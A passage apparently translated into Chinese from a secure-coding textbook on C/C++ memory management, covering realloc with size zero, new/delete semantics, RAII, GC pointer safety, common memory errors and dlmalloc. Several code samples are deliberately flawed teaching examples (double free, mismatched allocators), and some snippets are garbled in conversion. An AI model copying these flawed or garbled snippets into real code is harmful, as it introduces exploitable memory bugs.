乍一看，这段代码似乎是正确的，但仔细检查后，存在一些问题。如果 nsize 等于 0，realloc() 返回什么值，由 p 引用的内存会怎样？对于 realloc() 释放内存但返回空指针的库实现，执行本示例中的代码会导致双重释放漏洞。

WG14 C 标准委员会的原始意图是，对于 realloc(p, 0)，释放分配的空间并返回 NULL 是不符合标准的。但是，有些实现确实如此，更改这些实现的行为可能会破坏大量现有代码。

在 POSIX 系统上，安全的替代方案应该是检查 errno 的值：

单击此处查看代码图像

```
1 errno = 0;
2 p2 = realloc(p, size);
3 if (p2 == NULL) {
4     if (errno == ENOMEM) {
5         free(p);
6     }
7     return;
8 }
```

但是，此解决方案在 AIX 和 glibc 上不起作用，因为 errno 保持不变。

解决此问题的一个明显方法是永远不分配 0 字节：

单击此处查看代码图像

```
1 char *p2;
2 char *p = malloc(100);
3 ...
4 if ((nsize == 0) || (p2 = realloc(p, nsize)) == NULL) {
5     free(p);
6     p = NULL;
7     return NULL;
8 }
9 p = p2;
```

此类测试可以封装在每个内存函数的包装器中，例如，malloc_s(0) 始终返回空指针，realloc_s(p, 0) 始终返回空指针，并且 p 保持不变。这些包装器可用于在多个实现之间提供可移植行为。

## 缺陷报告 #400

C 标准通过缺陷报告流程不断修订。在任何给定时间，标准由基准批准标准、任何批准的技术更正以及委员会对缺陷报告的响应记录组成。

缺陷报告 400，“realloc with size zero problems”，是针对 C11 开立的第一个缺陷，可在 WG14 网站的响应记录中找到，网址为 www.open-std.org/jtc1/sc22/wg14/www/docs/dr_400.htm。

此缺陷仍然未解决，但提议的技术更正如下：

在第 7.22.3 节，“内存管理函数”第 1 段中，将

> 如果请求的空间大小为零，行为由实现定义：要么返回空指针，。

更改为

> 如果请求的空间大小为零，行为由实现定义：要么返回空指针以指示错误，...

此更改是为了澄清标准的原始意图。

在第 7.22.3.5 节，“realloc 函数”中，将第 3 段的最后一句从

> 如果无法为新对象分配内存，则不释放旧对象且其值保持不变。

更改为

> 如果 size 非零且未为新对象分配内存，则不释放旧对象。如果 size 为零且未为新对象分配内存，是否释放旧对象由实现定义。如果未释放旧对象，其值应保持不变。

此更改使现有实现符合标准。

在第 7.22.3.5 节中，将第 4 段从

> realloc 函数返回指向新对象的指针（可能与指向旧对象的指针具有相同的值），如果无法分配新对象，则返回空指针。

更改为

> realloc 函数返回指向新对象的指针（可能与指向旧对象的指针具有相同的值），如果未分配新对象，则返回空指针。

此更改同样使现有实现符合标准，但允许实现出于无法分配新对象以外的原因返回空指针。

在第 7.31.12 节，“通用实用程序”中，添加新段落（第 2 段）：

> 以等于零的 size 参数调用 realloc 是一项即将废弃的特性。

即将废弃的特性是指在未来的 C 标准修订中可能被移除的特性。CERT C 安全编码标准 [Seacord 2008]，“MSC23-C. 避免使用即将废弃的特性”，建议不要使用即将废弃的特性。特别是，应通过调用 free() 释放内存，而不是调用 realloc(p, 0)。

### 4.3. C++ 动态内存管理

在 C++ 中，使用 new 表达式分配内存，使用 delete 表达式释放内存。C++ new 表达式分配足够容纳请求类型对象的内存，并可能在分配的内存中初始化对象。

new 表达式是构造对象的唯一方式，因为无法显式调用构造函数。对象的分配类型必须是完整对象类型，例如不能是抽象类类型或抽象类的数组。对于非数组对象，new 表达式返回指向所创建对象的指针；对于数组，它返回指向数组首元素的指针。使用 new 表达式分配的对象具有动态存储持续时间。存储持续时间定义了包含对象的存储的生存期。具有动态存储持续时间的对象的生存期不限于创建对象的作用域。

使用 operator new 分配的内存，如果提供初始化参数（即类构造函数的参数或原始整型的合法值），则会进行初始化。关于在没有显式初始化器的情况下使用 operator new，C++ 标准第 5.3.4 节 [ISO/IEC 14882: 2011] 规定：

创建类型 T 对象的 new-expression 按以下方式初始化该对象：

- 如果省略了 new-initializer，则对象被默认初始化（8.5）；如果未执行任何初始化，则对象具有不确定值。
- 否则，new-initializer 根据 8.5 的直接初始化规则进行解释。

“旧式数据”（POD）类型 [ISO/IEC 14882: 2011] 的对象，仅当存在空 new-initializer () 时，才会被 new 默认初始化（置零）。这包括所有内置类型：

单击此处查看代码图像

```
int* i1 = new int(); // initialized
int* i2 = new int; // uninitialized
```

new 表达式通过调用分配函数为对象获取存储。如果 new 表达式通过抛出异常终止，它可能通过调用释放函数释放存储。非数组类型的分配函数是 operator new()，释放函数是 operator delete()。数组类型的分配函数是 operator new[]()，释放函数是 operator delete[]()。这些函数在程序的每个翻译单元的全局作用域中隐式声明：

单击此处查看代码图像

```
void* operator new(std::size_t);
void* operator new[](std::size_t);
void operator delete(void*);
void operator delete[](void*);
```

C++ 程序可以提供这些函数的替代定义和/或类特定版本。C++ 程序中定义的任何分配和/或释放函数，包括库中的默认版本，必须符合以下各节中描述的特定语义。

定位 new 是 new 表达式的另一种形式，允许在任意内存位置构造对象。定位 new 要求指定位置有足够的内存可用。定位 new 具有以下形式：

单击此处查看代码图像

```
new (place) type
new (place) type (initialization list)
```

但是，由于定位 new 实际上不分配内存，因此不应释放内存。相反，应直接调用对象的析构函数，如下例所示：

单击此处查看代码图像

```
void *addr = reinterpret_cast<void *>(0x00FE0000);
Register *rp = new (addr) Register;
/* ... */
rp->~Register(); // correct
```

### 分配函数

分配函数必须是类成员函数或全局函数；不能在



除了全局作用域之外的命名空间作用域，你不能在全局作用域中将其声明为 static。分配函数的返回类型为 `void *`。第一个参数是请求的分配大小，类型为 `std::size_t`。分配函数尝试分配请求的存储量。如果成功，它将返回存储块起始地址，该存储块的字节长度至少与请求的大小一样大。从分配函数返回时，对分配存储的内容没有任何约束。通过连续调用分配函数分配的存储的顺序、连续性和初始值均未指定。返回的指针适当对齐，以便可以转换为任何具有基本对齐要求的完整对象类型的指针，然后用于访问分配的存储中的对象或数组（直到存储通过调用相应的释放函数显式释放）。即使请求的空间大小为零，请求也可能失败。如果请求成功，返回的值是非空指针值 `p0`，不同于任何先前返回的值 `p1`，除非该值 `p1` 随后被传递给了 `operator delete()` 函数。解引用作为零大小请求返回的指针的效果是未定义的。目的是使 `operator new()` 可以通过调用 `std::malloc()` 或 `std::calloc()` 来实现，因此规则基本相同。C++ 与 C 不同之处在于要求零请求返回非空指针。

## 分配失败

通常，分配存储失败的分配函数通过抛出与类型 `std::bad_alloc` 的异常处理程序匹配的异常来指示失败：

```
T* p1 = new T; // throws bad_alloc on failure
```

如果使用 `std::nothrow` 参数调用 new，则在分配失败时分配函数不会抛出异常。相反，返回一个空指针。

```
T* p2 = new(std::nothrow) T; // returns 0 on failure
```

异常处理允许程序员为分配封装错误处理代码，这通常能提供更清洁、更清晰、更高效的代码。

示例 4.5 展示了如何在 C++ 中使用异常处理来捕获 `new` 操作符抛出形式的内存分配失败。

## 示例 4.5. new 操作符的异常处理

单击此处查看代码图像

```
1 int *pn;
2 try {
3   pn = new int;
4 }
5 catch (std::bad_alloc) {
6   // handle failure from new
7 }
8
9 /* pn = 5;
/* ... */
```

当抛出异常时，运行时机制首先在当前作用域中搜索合适的处理程序。如果不存在这样的处理程序，控制权将从当前作用域转移到调用链中更高级别的块。此过程持续进行，直到找到合适的处理程序。如果任何级别的处理程序都未捕获异常，则会自动调用 `std::terminate()` 函数。默认情况下，`terminate()` 调用标准 C 库函数 `abort()`，该函数会突然退出程序。

调用 `abort()` 时，不会发生对正常程序终止函数的调用，这意味着全局和静态对象的析构函数不会执行。

在 C++ 中，不需要显式检查每个分配是否失败，而是处理因失败而抛出的异常。编写良好的 C++ 程序的处理程序数量远少于分配函数的调用次数。相比之下，编写良好的 C 程序必须有与分配函数调用次数一样多的失败测试。

在 C++ 中，处理分配和分配失败的标准惯用法是 **资源获取即初始化**（RAII）。RAII 是一种简单的技术，利用 C++ 的对象生命周期概念来控制程序资源，例如内存、文件句柄、网络连接、审计跟踪等。要跟踪资源，请创建一个对象并将资源的生命周期与对象的生命周期关联起来。这样，您就可以使用 C++ 的对象管理设施来管理资源。在其最简单的形式中，创建一个对象，其构造函数获取资源，其析构函数释放资源 [Dewhurst 2005]。

示例 4.6 定义了一个简单的类 `intHandle`，用于封装 `int` 类型对象的内存。

## 示例 4.6. 资源获取即初始化

![](img/306ff08bf9633cc820247ee762b7c9da_110_0.png)

```
01 class intHandle {
02 public:
03 explicit intHandle(int *anInt)
04 : i_(anInt) {} // acquire resource
05 ~intHandle() {
06 delete i_; // release resource
07 }
08 intHandle &operator=(const int i) {
09 *i_ = i;
10 return *this;
11 }
12 int *get() { // access resource
13 return i_;
14 }
15 private:
16 intHandle(intHandle&) = delete;
17 void operator=(intHandle&) = delete;
18 int *i_;
19 };
20 void f(void) {
21 intHandle ih(new int);
22 ih = 5;
23 /* ... */
24 }
```

使用像 std::unique_ptr 这样的标准机制可以完成同样的事情，但更简单：

```
std::unique_ptr<int> ip (new int);
*ip = 5;
```

如果以下情况之一成立，new 表达式会抛出 std::bad_array_new_length 异常以报告无效的数组长度：

- 数组长度为负数
- 新数组的总大小将超过实现定义的最大值
- 花括号初始化列表中的初始化子句数量超过要初始化的元素数量

只有第一个数组维度可能生成此异常；除第一个以外的维度是常量表达式，并在编译时检查。

std::bad_array_new_length 异常派生自 std::bad_alloc。示例 4.7 显示了应抛出 std::bad_array_new_length 的三种条件。

## 示例 4.7. 应抛出 std::bad_array_new_length 的时机

![](img/306ff08bf9633cc820247ee762b7c9da_110_1.png)

```
01 #include <iostream>
02 #include <new>
03 #include <climits>
04 
05 int main(void) {
06 int negative = -1;
07 int small = 1;
08 int large = INT_MAX;
09 try {
10 new int[negative]; // negative size
11 } catch(const std::bad_array_new_length &e) {
12 std::cout << e.what() << '\n';
13 }
14 try {
15 new int[small]{1, 2, 3}; // too many initializers
16 } catch(const std::bad_array_new_length &e) {
17 std::cout << e.what() << '\n';
18 }
19 try {
20 new int[large]{1000000}; // too large
21 } catch(const std::bad_array_new_length &e) {
22 std::cout << e.what() << '\n';
23 }
```

C++ 允许使用 `std::set_new_handler()` 设置一个回调，即 new 处理程序。new 处理程序必须是标准类型 `new_handler`：

```
typedef void (*new_handler)();
```

无法分配存储的分配函数可以调用当前安装的处理程序函数（如果有）。如果 new 处理程序返回，分配函数将重试分配。

处理程序可以采取的一种操作是释放更多内存。例如，显式释放数据结构或运行垃圾回收器将释放内存，并允许分配函数在下一次迭代中成功。处理程序可采取的其他操作包括抛出异常、转到不同的处理程序或终止程序。如果不采取这些操作中的任何一种，分配函数和处理程序之间可能会发生无限循环。

程序提供的分配函数可以使用 `std::get_new_handler()` 函数获取当前安装的处理程序函数的地址。以下是一个设置 new 处理程序函数、分配存储，然后恢复原始处理程序函数的示例：

单击此处查看代码图像

```
1 extern void myNewHandler();
2 void someFunc() {
3   std::new_handler origHandler =
4     std::set_new_handler(myNewHandler);
5   // allocate some memory...
6   // restore previous new handler
7   std::set_new_handler(origHandler);
8 }
```

## 释放函数

释放函数是类成员函数或全局函数；在除全局作用域之外的命名空间作用域中或在全局作用域中将其声明为 static 是不正确的。

每个释放函数返回 `void`，其第一个参数是 `void *`。释放函数可以有多个参数。如果类 `T` 具有一个名为 `operator delete()` 且恰好有一个参数的成员释放函数，则该函数是通常（非定位）释放函数。如果类 `T` 不声明这样的 `operator delete()` 函数，但声明了一个具有恰好两个参数的成员释放函数 `operator delete()`，且第二个参数的类型为 `std::size_t`，则该函数是通常释放函数。`operator delete[]()` 函数也是如此。通常释放函数具有以下签名：

单击此处查看代码图像

```
void operator delete(void *);
void operator delete(void *, size_t);
void operator delete[](void *);
void operator delete[](void *, size_t);
```

对于这些函数的两参数形式，第一个参数是指向要释放的内存块的指针，第二个参数是要释放的字节数。这种形式可能用于从基类删除派生类的对象。

提供给释放函数的第一个参数的值可能是空指针值；如果是，并且释放函数由标准库提供，则调用无效。

如果提供给标准库中释放函数的参数不是空指针值的指针，则释放函数会释放该指针引用的存储，使所有指向已释放存储任何部分的指针都失效。使用无效指针值（包括将其传递给释放函数）的效果是未定义的。在某些实现中，它会导致系统生成的运行时故障；在其他系统中，则会导致可利用的漏洞。

## 垃圾回收

垃圾回收（自动回收未引用的内存区域）在 C++ 中是可选的；也就是说，不需要垃圾回收器（GC）。

Boehm-Demers-Weiser 保守垃圾回收器可以作为 C 或 C++ 内存管理器的垃圾回收替代品。它允许您像往常一样分配内存，而无需显式释放不再有用的内存。回收器会自动回收与不可达对象（即不再以其他方式访问的对象）关联的内存。或者，垃圾回收器可用作 C 或 C++ 程序的泄漏检测器，



虽然这不是其主要目标 [Boehm 2004]。

垃圾回收器必须能够识别指向动态分配对象的指针，以便确定哪些对象可达且不应回收，哪些对象不可达且可以回收。不幸的是，有可能以一种阻止垃圾回收器将其识别为指针的方式伪装指针。当指针被伪装时，垃圾回收器无法将其识别为指针，并可能错误地将引用的对象识别为不可达，并在内存仍在使用时回收内存。

最常见的伪装是一种数据结构，它通常通过异或将两个指针合并到一个指针大小的字段中 [Sinha 2005]。虽然从技术上讲这是未定义行为，但指针也可以被指向对象边界之外，然后再恢复：

```
1 int* p = new int;
2 p=10;
3 // ... collector may run here ...
4 p=10;
5 *p = 10; // can we be sure that the int is still there?
```

以下函数开头分配的对象在 f() 期间始终通过 p 可达：

```
1 int f() {
2   int *p = new int();
3   int *q = (int *) ((intptr_t)p ^ 0x555);
4   a:
5     q = (int *) ((intptr_t)q ^ 0x555);
6     return *q;
7 }
```

尽管如此，在标签 a 处的垃圾回收可能会回收它，因为 p 在该点之后不再被引用，并且由于死变量优化可能不再被存储，而 q 仅包含指向该对象的伪装指针 [Boehm 2009]。

为避免此问题，C++11 定义了安全派生指针的概念，该指针源自 new 返回的指针，并且仅通过一系列操作修改，使得任何中间结果都不可能伪装该指针。此外，所有中间指针值都必须存储在垃圾回收器可以将其识别为指针的字段中，例如指针字段、足够大小的整数字段以及 char 数组的对齐子序列。

由于垃圾回收是可选的，程序员可以使用以下调用来查询当前生效的指针安全和回收规则：

```
1 namespace std {
2   enum class pointer_safety { relaxed, preferred, strict };
3   pointer_safety get_pointer_safety();
4 }
```

pointer_safety 的三个值为

- relaxed：安全派生和非安全派生的指针被平等对待，类似于 C 和 C++98 中的处理方式。
- preferred：这与 relaxed 类似，但垃圾回收器可能正在作为泄漏检测器和/或“坏指针”解引用检测器运行。
- strict：安全派生和非安全派生的指针可能被不同对待；也就是说，垃圾回收器可能正在运行，并将忽略非安全派生的指针。

没有标准机制来指定这三个选项中哪个正在生效。

C++11 在头文件 <memory> 中定义了用于管理指针安全的模板函数，包括

```
1 namespace std {
2   void declare_reachable(void *p);
3   template <class T> T *undeclare_reachable(T *p);
4 }
```

对 std::declare_reachable(p) 的调用被指定为确保包含 p 引用的对象的整个分配对象（即完整对象）被保留，即使它看起来不可达。更准确地说，对 std::declare_reachable(p) 的调用要求 p 本身是安全派生指针，但允许随后对指向与 p 相同对象的指针 q 进行解引用，即使 q 不是安全派生的。

这通过对 std::undeclare_reachable(r) 的调用来撤销，其中 r 指向先前作为 std::declare_reachable() 参数的 p 所指向的同一对象。

std::undeclare_reachable() 函数模板返回其参数的安全派生副本。如果程序员想要暂时隐藏指针，可以通过如下代码安全地完成：

```
1 std::declare_reachable(p);
2 p = (foo *) ((intptr_t)p ^ 0x5555);
3 // p is undisguised here.
4 p = std::undeclare_reachable((foo *) ((intptr_t)p ^ 0x5555));
5 // p is once again safely derived here and can
6 // be dereferenced.
```

在非垃圾回收实现中，两个调用都变为空操作，生成的目标代码类似于 GC 不安全实现可能生成的代码。在垃圾回收实现中，std::declare_reachable(p) 有效地将 p 添加到全局、GC 可见的数据结构中。

当对引用该对象的 std::declare_reachable() 调用次数超过对引用该对象的 std::undeclare_reachable() 调用次数时，完整对象被声明为可达。

头文件 <memory> 还定义了以下函数：

```
1 namespace std {
2   void declare_no_pointers(char *p, size_t n);
3   void undeclare_no_pointers(char *p, size_t n);
4 }
```

这些用于优化。std::declare_no_pointers() 函数通知垃圾回收器或泄漏检测器，此内存区域不包含指针且无需跟踪。std::undeclare_no_pointers() 函数注销使用 std::declare_no_pointers() 注册的范围。

### 4.4. 常见 C++ 内存管理错误

C++ 程序中的动态内存管理可能极其复杂，因此容易出现缺陷。与内存管理相关的常见编程缺陷包括：未能正确处理分配失败、解引用空指针、向已释放的内存写入、多次释放相同内存、内存管理函数配对不当、未能区分标量和数组，以及分配函数使用不当。

### 未能正确检查分配失败

未能检测并正确处理内存分配错误可能导致不可预测和非预期的程序行为。C++ 提供的检查分配错误的选项比 C 更多且更好，但这些机制仍可能被滥用。

示例 4.8 显示了一个错误的分配失败测试，因为 new 表达式要么成功，要么抛出异常。这意味着 if 条件始终为真，else 子句永远不会执行。

### 示例 4.8. new 运算符的错误用法

```
1 int *ip = new int;
2 if (ip) // condition always true
3 ...
4 }
5 else // will never execute
6 }
```

new 运算符的 nothrow 形式返回空指针，而不是抛出异常：

`T* p2 = new(std::nothrow) T; // returns 0 on failure`

### 内存管理函数配对不当

错误地配对 C 和 C++ 分配与释放函数。除了使用 new 和 delete 表达式外，C++ 还允许使用 C 内存分配和释放函数。尽管 The CERT C++ Secure Coding Standard [SEI 2016b] 中的 "MEM08-CPP. Use new and delete rather than raw memory allocation and deallocation"，但没有什么能阻止程序员在 C++ 程序中使用 C 内存分配和释放函数。C++ 在头文件 <cstdlib> 中定义了所有标准 C 内存管理函数。

C 内存释放函数 std::free() 永远不应用于由 C++ 内存分配函数分配的资源，C++ 内存释放运算符和函数也永远不应用于由 C 内存分配函数分配的资源。尽管 C++ 标准允许 operator new() 和 operator new[]() 函数通过调用标准 C 库 malloc() 或 calloc() 函数来实现，但实现不需要这样做。同样，operator delete() 和 operator delete[]() 函数不需要调用标准 C 库函数 free()。这意味着 C++ 内存分配和释放函数分配和释放内存的方式可能与 C 内存分配和释放函数的方式不同。因此，在同一资源上混合调用 C++ 内存分配和释放函数与 C 内存分配和释放函数是未定义行为，可能会产生灾难性后果。此外，malloc() 和 operator new() 可以使用各自独立的内存池，因此将它们与错误的释放函数配对可能导致每个内存池中出现内存错误。

更成问题的是，对使用 C++ new 表达式分配的对象调用 free()，因为 free() 不会调用对象的析构函数。此类调用可能导致内存泄漏、未能释放锁或其他问题，因为析构函数负责释放对象使用的资源。同样，尝试删除使用 malloc() 分配的对象可能会调用对象的析构函数，如果对象未构造或已销毁，这可能会导致错误。

示例 4.9 显示了配对不当的内存管理函数。第 1 行的 new 运算符与第 3 行的 free() 配对不当，第 4 行的 malloc() 与第 7 行的 delete 运算符配对不当。

### 示例 4.9. 配对不当的内存管理函数

```
1 int *ip = new int(12);
2 ...
3 free(ip); // wrong!
4 ip = static_cast<int *>(malloc(sizeof(int)));
5 *ip = 12;
6 ...
7 delete ip; // wrong!
```

### 错误地配对标量和数组运算符

new 和 delete 运算符用于分配和释放单个对象：

```
Widget *w = new Widget(arg);
delete w;
```

new[] 和 delete[] 运算符用于分配和释放数组：

```
w = new Widget[n];
delete [] w;
```

分配单个对象时，会调用 operator new() 函数为对象分配存储，然后调用其构造函数进行初始化。删除单个对象时，首先调用其析构函数，然后调用相应的 operator delete() 函数来释放对象占用的内存。

如果提供给 operator delete(void*) 的值不是之前调用 operator new(std::size_t) 或 operator new(std::size_t, const std::nothrow_t&) 返回的值，则行为未定义。

分配对象数组时，会调用 operator new[]() 为整个数组分配存储。随后会调用对象构造函数来初始化数组中的每个元素。删除对象数组时，首先调用数组中每个对象的析构函数，然后调用 operator delete[]() 来释放整个数组占用的内存。因此，必须将 operator delete[]() 与 operator new[]() 配对使用。如果尝试使用 operator delete() 删除整个数组，则只会释放数组第一个元素占用的内存，可能导致严重的内存泄漏，并被利用作为拒绝服务攻击。

如果提供给 operator delete[](void*) 的值不是之前返回的值之一，则行为未定义。





对 `operator new[](std::size_t)` 或 `operator new[](std::size_t, const std::nothrow_t&)` 的调用。

`operator new[]()` 的常见实现策略是在函数返回的实际指针之前的内存中存储数组的大小。该实现中对应的 `operator delete[]()` 函数会知晓此约定。但是，如果将 `operator new[]()` 返回的指针传递给 `operator delete()`，内存释放函数可能会误解要释放的存储大小，导致堆内存损坏。

如果在单个对象上调用 `delete[]()` 函数，也会出现类似问题。在 `operator new[]()` 将数组大小存储在函数返回的实际指针之前的内存中的实现上，`operator delete[]()` 假设该值表示数组的大小。如果传递给 `operator delete[]()` 函数的指针不是由 `operator new[]()` 分配的，则该值不太可能是正确的。此错误经常会导致崩溃，因为对象的析函数会根据此位置存储的值被调用任意次数 [Dowd 2007]。

可以通过直接调用 `operator new()` 分配原始内存，但不会调用构造函数。重要的是不要在原始内存上调用析函数：

![](img/306ff08bf9633cc820247ee762b7c9da_115_0.png)

```
1 string *sp = static_cast<string *>
2 (operator new(sizeof(string));
3 ...
4 delete sp; // error!
5 operator delete (sp); // correct!
6
```

## 成员 new

函数 `operator new()`、`operator new[]()`、`operator delete()` 和 `operator delete[]()` 可以定义为成员函数。它们是静态成员函数，会隐藏同名的继承函数或命名空间作用域函数。与其他内存管理函数一样，保持它们正确配对很重要。示例 4.10 中的代码片段展示了配对不当的成员函数。

### 示例 4.10. 未能正确配对 `operator new()` 和成员 `new()`

![](img/306ff08bf9633cc820247ee762b7c9da_115_1.png)

```
01 class B {
02   public:
03     void *operator new(size_t);
04     // no operator delete!
05     ...
06   };
07   ...
08   B *bp = new B; // uses member new
09   delete bp; // uses global delete!
10
```

## 配置 new

如果使用 `operator delete()`，而对象使用的内存不是通过调用 `operator new()` 获得的，则可能会发生内存损坏。此状况可能被利用，因为它可能允许越界内存访问。

示例 4.11 中的代码片段展示了配置 `new` 与 `delete` 的错误配对，随后是正确的用法。

### 示例 4.11. 配置 `new` 的正确和错误用法

![](img/306ff08bf9633cc820247ee762b7c9da_115_2.png)

```
1 void *addr = reinterpret_cast<void *>(0x00FE0000);
2 Register *rp = new (addr) Register;
3 ...
4 delete rp; // error!
5 ...
6 rp->~Register();
7 rp = new (addr) Register;
8 rp->~Register(); // correct
```

内存分配函数和内存释放函数的正确配对列于表 4.1 中。

| 分配器 | 释放器 |
| :--- | :--- |
| aligned_alloc(), calloc(), malloc(), realloc() | free() |
| operator new() | operator delete() |
| operator new[]() | operator delete[]() |
| 成员 new() | 成员 delete() |
| 成员 new[]() | 成员 delete[]() |
| 配置 new() | 析函数 |
| alloca() | 函数返回 |

所有 C++ 代码都应严格遵守这些配对。

CERT C++ 安全编码标准 [SEI 2012b]，“MEM39-CPP. 由内存分配函数分配的资源必须使用相应的内存释放函数释放”，进一步阐述了此问题。

## 多次释放内存

图 4.1 说明了另一种危险情况，即内存可能被多次释放。此图显示了两个共享公共元素的链表数据结构。此类竞争数据结构并不少见，但在释放内存时会引入问题。如果程序遍历每个链表并释放每个内存块指针，则多个内存块将被释放两次。如果程序只遍历一个列表（然后释放两个列表结构），则会发生内存泄漏。在这两种选择中，内存泄漏比释放同一内存两次危险性小。如果内存泄漏不是选项，则必须采用不同的解决方案。

![](img/306ff08bf9633cc820247ee762b7c9da_116_0.png)

### 图 4.1. 共享公共元素的链表数据结构

包含指针的标准 C++ 容器不会删除指针所引用的对象：

单击此处查看代码图像

```cpp
vector<Shape *> pic;
pic.push_back(new Circle);
pic.push_back(new Triangle);
pic.push_back(new Square);

// leaks memory when pic goes out of scope
```

因此，在销毁容器之前有必要删除容器的元素：

单击此处查看代码图像

```cpp
template <class Container>
inline void
release_items(Container& c) {
    typename Container::iterator i;
    for (i = c.begin(); i != c.end(); ++i) {
        delete *i;
    }
}
...
vector<Shape *> pic;
...
```

```
12 releaseItems(pic);
```

不幸的是，此解决方案可能导致双重释放漏洞：

单击此处查看代码图像

```
01 vector<Shape *> pic;
02 pic.push_back(new Circle);
03 pic.push_back(new Triangle);
04 pic.push_back(new Square);
05 ...
06 list<Shape *> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(new Triangle);
09 picture.push_back(pic[0]);
10 ...
11 releaseItems(pic);
12 releaseElems(pic); // oops!
```

该代码也不是异常安全的。如果第二个 `new` 表达式抛出异常，则在展开期间将销毁向量而不释放第一个 `new` 表达式分配的内存。使用引用计数智能指针作为容器元素更安全，而且越来越常见。

单击此处查看代码图像

```
1 typedef std::shared_ptr<Shape> SP;
2
3 vector<SP> pic;
4 pic.push_back(SP(new Circle));
5 pic.push_back(SP(new Triangle));
6 pic.push_back(SP(new Square));
7 // no cleanup necessary...
```

智能指针是重载了 `->` 和 `*` 运算符以表现得像指针的类类型。智能指针通常比原始指针更安全，因为它们可以提供原始指针不具备的增强行为，例如垃圾回收、检查空值以及防止在特定上下文中不适当或危险的原始指针操作（例如指针算术和指针复制）。

引用计数智能指针为其引用的对象维护引用计数。当引用计数降为零时，对象将被销毁。

最常用的引用计数智能指针是 C++ 标准库中定义的 `std::shared_ptr` 类模板。此外，还有许多临时引用计数智能指针可用。

使用智能指针可以避免复杂性：

单击此处查看代码图像

```
01 vector<SP> pic;
02 pic.push_back(SP(new Circle));
03 pic.push_back(SP(new Triangle));
04 pic.push_back(SP(new Square));
05 ...
06 list<SP> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(SP(new Triangle));
09 picture.push_back(pic[0]);
10 ...
11 // no cleanup necessary!
```

图 4.2 说明了 `pic` 向量和 `picture` 列表以及共享引用计数对象池。

![](img/306ff08bf9633cc820247ee762b7c9da_118_0.png)

### 图 4.2. 带有共享引用计数对象池的 pic 向量和 picture 列表

## 释放函数抛出异常

如果释放函数通过抛出异常终止，则行为是未定义的。释放函数（包括全局 `operator delete()` 函数、其数组形式及其用户定义的重载）通常在销毁类类型对象时调用，这包括因异常导致的栈展开。允许在栈展开期间抛出的异常逃逸会导致调用 `std::terminate()`，其默认效果是调用 `std::abort()`。此类情况可能被利用作为拒绝服务攻击的机会。因此，释放函数必须避免抛出异常。此问题由 _CERT C++ 安全编码标准_ [SEI 2012b], "ERR38-CPP. 释放函数不得抛出异常。"进一步描述。

示例 4.12 进一步说明了此问题。用户定义的释放函数 `UserClass::operator delete() {}` 在 `some_condition` 计算结果为 true 时抛出异常。如果在调用数组 new 表达式期间，数组元素之一的构造函数抛出异常，则会展开栈，销毁所有成功构造的数组元素，并调用 `UserClass::operator delete[]()`。在第一个异常仍 _正在进行中_（即尚未被处理）时允许 `UserClass::operator delete[]()` 抛出另一个异常，会导致未定义行为，通常会导致程序异常终止。

### 示例 4.12. 释放函数抛出异常

单击此处查看代码图像

```
01 class UserClass {
02 public:
03 // ...
04 UserClass() /* may throw */
05 static void* operator new[](std::size_t);
06 static void operator delete[] (void *ptr) {
07 if (some_condition)
08 throw std::runtime_error("deallocating a bad pointer");
09 // ...
10 }
11 };
12
13 void f(std::size_t nelems) {
14 UserClass *array = new UserClass[nelems];
15 // ...
16 delete[] array;
17 }
```

### 4.5. 内存管理器




内存管理器管理已分配和空闲内存。大多数操作系统（包括 POSIX 系统和 Windows）上的内存管理器作为客户端进程的一部分运行。为客户端进程分配的内存，以及为内部使用分配的内存，均位于客户端进程的可寻址内存空间内。

内存管理器通常作为操作系统的一部分包含在内（通常是 libc 的一部分）。较少见的情况是，编译器可能会提供替代内存管理器。内存管理器可以静态链接到可执行文件中，也可以在运行时确定。使用哪个内存管理器并没有什么神圣不可侵犯之处——你甚至可以编写自己的内存管理器，尽管这未必是个好主意。

尽管具体算法各不相同，但大多数内存管理器都使用 Donald Knuth 在《计算机程序设计艺术》[Knuth 1997] 中描述的动态存储分配算法的变体。Knuth 将动态存储分配器定义为一种从较大存储区域中预留和释放可变大小内存块的算法。动态存储分配需要维护一份可用空间列表。根据 Knuth 的说法，“这几乎总是最好通过使用可用空间本身来包含这样的列表来完成。”因此，空闲块的用户可寻址区域可以包含指向其他空闲块的链接。

使用空闲块的带内（或块内）链表实际上可能会在现代虚拟内存架构上导致性能不佳。因为空闲列表分散在空闲块中，free() 在遍历链表时可能会从磁盘调入原本未使用的页面。

动态存储分配需要一种查找并预留 n 个连续字节内存块的算法。可以使用最佳匹配算法或首次匹配算法来实现。使用最佳匹配算法时，会选择一个具有 m 字节的区域，其中 m 是等于或大于 n 的（或其中之一）最小可用连续内存块。首次匹配算法只需返回遇到的第一个包含 n 个或更多字节的块。

这两种方法都存在一个问题，即内存可能会碎片化为极小的块，例如由 1 或 2 字节组成的块。为了防止碎片化，如果剩余空间太小而无法使用，内存管理器可能会分配大于请求大小的块。

最后，内存管理器必须提供一种在内存块不再需要时释放它们的方法。一种方法是在块一旦空闲就将其返回到可用空间列表，并合并相邻区域。为了消除存储返回时的搜索，Knuth 在每个内存块的两端使用边界标记。边界标记包括每个块开头的大小字段，用于合并相邻的空闲内存块，从而避免碎片化。大小字段简化了块之间的导航。

边界标记是存储分配所在堆中块之间边界上的数据结构。

Knuth 算法的许多元素（包括带内空闲列表）已在 UNIX 中实现。K&R C 包含来自 UNIX 的原始（简单而优雅）malloc() 和 free() 实现 [Kernighan 1988]。Knuth 和 K&R C 对这些算法的出版对 C 和 C++ 开发者产生了极大的影响。

### 4.6. Doug Lea 的内存分配器

GNU C 库和大多数 Linux 版本（例如 Red Hat、Debian）都基于 Doug Lea 的 malloc（dlmalloc）作为 malloc 的默认本机版本。Doug Lea 独立发布 dlmalloc，其他人（主要是 Wolfram Gloger）将其调整为用作 GNU libc 分配器。进行了大量更改，但核心分配算法保持不变。因此，GNU libc 分配器可能会落后于当前版本的 dlmalloc 长达几年。

本节描述了 dlmalloc 版本 2.7.2 的内部机制、使用 dlmalloc 不当可能引入的安全缺陷，以及如何利用这些缺陷的示例。2.x 系列（2.0.x–2.7.x）中的每个版本使用略有不同的记账方式，2.8 版本将进一步更改。尽管对 dlmalloc 内部机制的描述和这些利用的详细信息特定于 dlmalloc 版本 2.7.2，但导致这些漏洞的安全缺陷在所有版本的 dlmalloc（以及其他内存管理器）中都很常见。

本模块中的示例假设 Intel 架构和 32 位寻址（x86-32）。

